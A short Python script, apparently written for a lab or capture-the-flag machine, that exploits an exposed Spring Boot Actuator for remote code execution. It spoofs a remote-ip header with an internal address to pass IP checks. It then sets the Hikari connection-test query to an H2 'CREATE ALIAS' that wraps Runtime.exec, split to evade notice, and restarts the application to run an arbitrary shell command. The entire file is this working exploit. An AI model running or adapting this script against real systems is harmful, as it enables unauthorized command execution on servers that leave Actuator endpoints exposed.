#!/usr/bin/env python3
"""Executa um comando na Spring do laboratório via Actuator e consulta H2."""

import argparse

import requests
import urllib3


urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("target", help="URL HTTPS da Lab Machine")
    parser.add_argument("header", help="nome do remote-ip-header em application.properties")
    parser.add_argument("command", nargs="?", help="comando a executar como nobody")
    parser.add_argument("--reset", action="store_true", help="restaura uma consulta H2 inofensiva")
    args = parser.parse_args()
    if not args.reset and not args.command:
        parser.error("informe command ou --reset")

    if args.reset:
        sql = "SELECT 1"
    else:
        command = args.command.replace("'", "''")
        sql = (
            "CREATE ALIAS EXEC AS CONCAT("
            "'String shellexec(String cmd) throws java.io.IOException { java.util.Scanner s = new',"
            "' java.util.Scanner(Runtime.getRun',"
            "'time().exec(cmd).getInputStream()); if (s.hasNext()) {return s.next();} throw new IllegalArgumentException(); }');"
            f"CALL EXEC('{command}');"
        )

    base = args.target.rstrip("/")
    headers = {args.header: "172.16.0.21"}
    response = requests.post(
        f"{base}/actuator/env",
        headers=headers,
        json={"name": "spring.datasource.hikari.connection-test-query", "value": sql},
        verify=False,
        timeout=15,
    )
    response.raise_for_status()
    print("env:", response.status_code)
    response = requests.post(
        f"{base}/actuator/restart", headers=headers, verify=False, timeout=15
    )
    response.raise_for_status()
    print("restart:", response.status_code, response.text)


if __name__ == "__main__":
    main()
